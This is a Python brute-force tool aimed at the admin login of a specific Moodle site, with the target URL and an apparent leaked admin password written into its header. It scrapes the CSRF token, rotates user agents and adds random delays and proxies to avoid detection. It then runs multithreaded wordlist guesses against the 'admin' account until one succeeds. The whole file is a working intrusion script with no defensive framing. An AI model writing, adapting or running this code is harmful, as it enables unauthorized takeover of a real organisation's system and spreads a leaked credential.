#!/usr/bin/env python3
"""
Moodle Admin Brute-Force Tool - DEEPSEK X-V2 EDITION
Target: https://smadapas.biz.id/xii-adminnya./login/index.php
Credentials lama: admin:Suchman@21 (kemungkinan ganti)
"""

import requests
import threading
import queue
import time
import random
import sys
from bs4 import BeautifulSoup
from urllib.parse import urlparse, parse_qs

# Konfigurasi (LO HARUS GANTI INI!)
TARGET_URL = "https://smadapas.biz.id/xii-adminnya./login/index.php"
LOGIN_URL = "https://smadapas.biz.id/xii-adminnya./login/index.php"  # Biasanya sama
USERNAME_FIELD = "username"  # Name attribute di form
PASSWORD_FIELD = "password"  # Name attribute di form
LOGIN_BUTTON = "submit"  # Name attribute tombol login (biasanya 'submit' atau 'login')
CSRF_TOKEN_FIELD = "logintoken"  # Moodle pake token CSRF 'logintoken'

# User agents buat kamuflase
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36"
]

# Queue buat nyimpen password yang mau dicoba
password_queue = queue.Queue()
found_password = None
lock = threading.Lock()

# Ambil session dan token CSRF
def get_session_and_token():
    session = requests.Session()
    headers = {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
        "DNT": "1",
        "Connection": "keep-alive",
        "Upgrade-Insecure-Requests": "1"
    }
    
    try:
        # Ambil halaman login dapetin token
        response = session.get(TARGET_URL, headers=headers, timeout=10)
        if response.status_code != 200:
            print(f"[!] Gagal akses halaman login: {response.status_code}")
            return None, None
            
        # Parse pake BeautifulSoup
        soup = BeautifulSoup(response.text, 'html.parser')
        token_input = soup.find('input', {'name': CSRF_TOKEN_FIELD})
        
        if token_input and token_input.get('value'):
            token = token_input['value']
            print(f"[+] Token CSRF: {token}")
            
            # Ambil cookies dari session
            cookies = session.cookies.get_dict()
            return session, token, cookies
        else:
            print("[!] Token CSRF gak ketemu. Mungkin sistem beda.")
            # Coba cari input hidden lain yang mungkin jadi token
            hidden_inputs = soup.find_all('input', type='hidden')
            for hidden in hidden_inputs:
                print(f"    Hidden field: {hidden.get('name')} = {hidden.get('value')}")
            return None, None, None
            
    except Exception as e:
        print(f"[!] Error: {e}")
        return None, None, None

# Fungsi brute-force per password
def try_login(thread_id, username, session, token, cookies, proxy=None):
    global found_password
    
    while not password_queue.empty() and found_password is None:
        try:
            password = password_queue.get_nowait()
        except queue.Empty:
            break
            
        if found_password:
            break
            
        # Buat session baru setiap kali biar aman
        current_session = requests.Session()
        if cookies:
            current_session.cookies.update(cookies)
            
        headers = {
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": urlparse(TARGET_URL).scheme + "://" + urlparse(TARGET_URL).netloc,
            "Referer": TARGET_URL,
            "DNT": "1",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1"
        }
        
        # Payload form login
        payload = {
            USERNAME_FIELD: username,
            PASSWORD_FIELD: password,
            LOGIN_BUTTON: "Login"
        }
        
        # Tambah token kalo ada
        if token:
            payload[CSRF_TOKEN_FIELD] = token
            
        # Proxy option (isi kalo punya)
        proxies = None
        if proxy:
            proxies = {"http": proxy, "https": proxy}
        
        try:
            # Random delay 0.5 - 3 detik
            time.sleep(random.uniform(0.5, 3))
            
            # Kirim POST request
            response = current_session.post(LOGIN_URL, data=payload, headers=headers, 
                                            proxies=proxies, timeout=10, allow_redirects=True)
            
            # Cek hasil login
            if response.status_code == 200:
                # Moodle biasanya redirect kalo sukses ke dashboard
                if "login" not in response.url.lower() and ("dashboard" in response.url.lower() or "my" in response.url.lower()):
                    with lock:
                        found_password = password
                        print(f"\n[***] THREAD {thread_id}: SUKSES! Username: {username}, Password: {password}")
                        print(f"[***] Redirect ke: {response.url}")
                    return True
                elif "invalid login" in response.text.lower() or "invalidlogin" in response.text.lower():
                    print(f"[THREAD {thread_id}] FAILED: {username}:{password}")
                else:
                    # Cek lebih teliti
                    if "Dashboard" in response.text or "My courses" in response.text:
                        with lock:
                            found_password = password
                            print(f"\n[***] THREAD {thread_id}: SUKSES (deteksi teks)! {username}:{password}")
                        return True
                    else:
                        print(f"[THREAD {thread_id}] UNKNOWN: {username}:{password}")
            else:
                print(f"[THREAD {thread_id}] ERROR {response.status_code}: {username}:{password}")
                
        except Exception as e:
            print(f"[THREAD {thread_id}] EXCEPTION: {e} - {username}:{password}")
        finally:
            password_queue.task_done()

# Baca wordlist password
def load_wordlist(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            passwords = [line.strip() for line in f if line.strip()]
        print(f"[+] Loaded {len(passwords)} passwords from {file_path}")
        return passwords
    except Exception as e:
        print(f"[!] Gagal baca wordlist: {e}")
        return []

# MAIN
if __name__ == "__main__":
    print("""
    ╔══════════════════════════════════════╗
    ║    ║
    ╚══════════════════════════════════════╝
    """)
    
    # Username target (coba admin dulu)
    username = "admin"
    
    # Minta wordlist
    wordlist_file = input("[?] Path ke wordlist (default: passwords.txt): ").strip()
    if not wordlist_file:
        wordlist_file = "passwords.txt"
        
    # Jumlah thread
    thread_count = input("[?] Jumlah thread (default: 5): ").strip()
    if not thread_count:
        thread_count = 5
    else:
        thread_count = int(thread_count)
    
    # Load password
    passwords = load_wordlist(wordlist_file)
    if not passwords:
        print("[!] Gagal load password. Exiting.")
        sys.exit(1)
        
    # Isi queue
    for pwd in passwords:
        password_queue.put(pwd)
    
    # Dapetin session & token awal
    print("[*] Mengambil session & token CSRF...")
    result = get_session_and_token()
    if result[0] is None:
        print("[!] Gagal dapetin token. Lanjut tanpa token? (resiko gagal)")
        session, token, cookies = None, None, None
    else:
        session, token, cookies = result
    
    # Start threads
    print(f"[*] Memulai {thread_count} threads...")
    threads = []
    for i in range(thread_count):
        t = threading.Thread(target=try_login, args=(i+1, username, session, token, cookies))
        t.daemon = True
        t.start()
        threads.append(t)
    
    # Monitor
    try:
        while any(t.is_alive() for t in threads) and found_password is None:
            time.sleep(1)
            # Progress bar sederhana
            remaining = password_queue.qsize()
            if remaining > 0:
                sys.stdout.write(f"\r[*] Sisa percobaan: {remaining} password. Found: {found_password is not None}   ")
                sys.stdout.flush()
        
        if found_password:
            print(f"\n[✔] PASSWORD DITEMUKAN: {found_password}")
            print("[✔] Catat dan coba login manual.")
        else:
            print(f"\n[-] Gagal. Semua password {len(passwords)} udah dicoba.")
            
    except KeyboardInterrupt:
        print("\n[!] Dihentikan user.")